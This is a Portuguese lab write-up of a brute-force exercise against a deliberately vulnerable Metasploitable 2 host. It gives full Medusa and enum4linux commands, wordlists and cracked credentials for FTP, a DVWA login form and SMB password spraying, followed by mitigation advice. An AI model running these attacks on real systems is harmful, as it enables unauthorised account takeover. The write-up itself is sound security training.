# Desafio Brute Force — Kali Linux + Medusa

Dec 7, 2026 · @Varlei

## Resumo dos ataques

| Serviço | Ferramenta | Resultado |
| --- | --- | --- |
| FTP | Medusa (`-M ftp`) | `msfadmin:msfadmin` — SUCCESS |
| DVWA (formulário web) | Medusa (`-M web-form`) | `admin:password` — SUCCESS |
| SMB (password spraying) | `enum4linux` + Medusa (`-M smbnt`) | `msfadmin:msfadmin` — SUCCESS (ADMIN$) |

## Ataque 1 — FTP

**Alvo:** Metasploitable 2 (`192.168.56.101`), serviço `vsftpd 2.3.4` na porta 21.

**Wordlists**

```
users.txt
msfadmin
admin
root
user
ftp
```

```
pass.txt
123456
password
msfadmin
admin
toor
```

**Comando**

```
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
```

**Resultado**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

**Validação manual**

```
ftp 192.168.56.101
Name: msfadmin
Password: msfadmin
```

Login confirmado com sucesso (prompt `ftp>` acessível).

## Ataque 2 — DVWA (formulário web)

**Alvo:** módulo "Brute Force" do DVWA v1.0.7, em `/dvwa/vulnerabilities/brute/`, nível de segurança **Low**.

**Formulário identificado** (via código-fonte da página)

```html
<form action="#" method="GET">
  <input type="text" name="username">
  <input type="password" name="password">
  <input type="submit" value="Login" name="Login">
</form>
```

Sem token anti-CSRF no nível Low, permitindo automação via GET.

**Sessão necessária:** cookie `PHPSESSID` (+ `security=low`) capturado via DevTools (aba Rede) de uma sessão logada como `admin`.

**Comando**

```
medusa -h 192.168.56.101 -u admin -P pass.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"incorrect" \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=<valor-da-sessao>"
```

**Resultado**

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

## Ataque 3 — SMB (password spraying)

**Alvo:** Samba (portas 139/445) no Metasploitable 2.

**Enumeração de usuários** (sessão nula)

```
enum4linux -U 192.168.56.101
```

Retornou uma lista extensa de contas do sistema via RID cycling, incluindo `msfadmin`, `user`, `root`, `postgres`, `mysql`, `ftp`, `backup`, entre outras.

**Wordlists para password spraying** (poucas senhas comuns contra vários usuários)

```
users_smb.txt
msfadmin
user
root
service
postgres
mysql
ftp
backup
```

```
pass_smb.txt
msfadmin
password
123456
toor
```

**Comando**

```
medusa -h 192.168.56.101 -U users_smb.txt -P pass_smb.txt -M smbnt
```

**Resultado**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

Nenhuma outra conta testada (`user`, `root`, `service`, `postgres`, `mysql`, `ftp`) apresentou senha válida entre as testadas — resultado negativo também é uma evidência válida do exercício.

## Mitigação recomendada

| Serviço | Recomendações |
| --- | --- |
| FTP | Desativar contas padrão/fracas, trocar credenciais, migrar para FTPS/SFTP, bloqueio de conta após N tentativas, `fail2ban` para banir IPs com tentativas repetidas |
| DVWA / aplicações web | Política de senha forte, bloqueio de conta ou CAPTCHA após tentativas falhas, rate limiting, MFA, manter proteção anti-CSRF ativa (não usar nível Low em produção), WAF |
| SMB | Desabilitar sessões nulas (enumeração anônima), desabilitar SMBv1, política de senha forte, bloqueio de conta, MFA, segmentação de rede, monitoramento/alerta de tentativas de login falhas |

**Observação geral:** os três serviços caíram para a mesma credencial (`msfadmin:msfadmin` ou `admin:password`), evidenciando o risco do **reaproveitamento de senha** entre sistemas diferentes — comprometer um serviço fraco pode abrir caminho para os demais.

## Próximos passos

- [ ] Criar repositório público no GitHub
- [ ] Montar `README.md` final reaproveitando as seções deste documento
- [ ] Incluir as wordlists usadas (`users.txt`, `pass.txt`, `users_smb.txt`, `pass_smb.txt`)
- [ ] Organizar capturas de tela em uma pasta `/images` (tela de sucesso do Medusa em cada serviço, login validado no FTP e no DVWA)
- [ ] Revisar o texto final e enviar o link do repositório
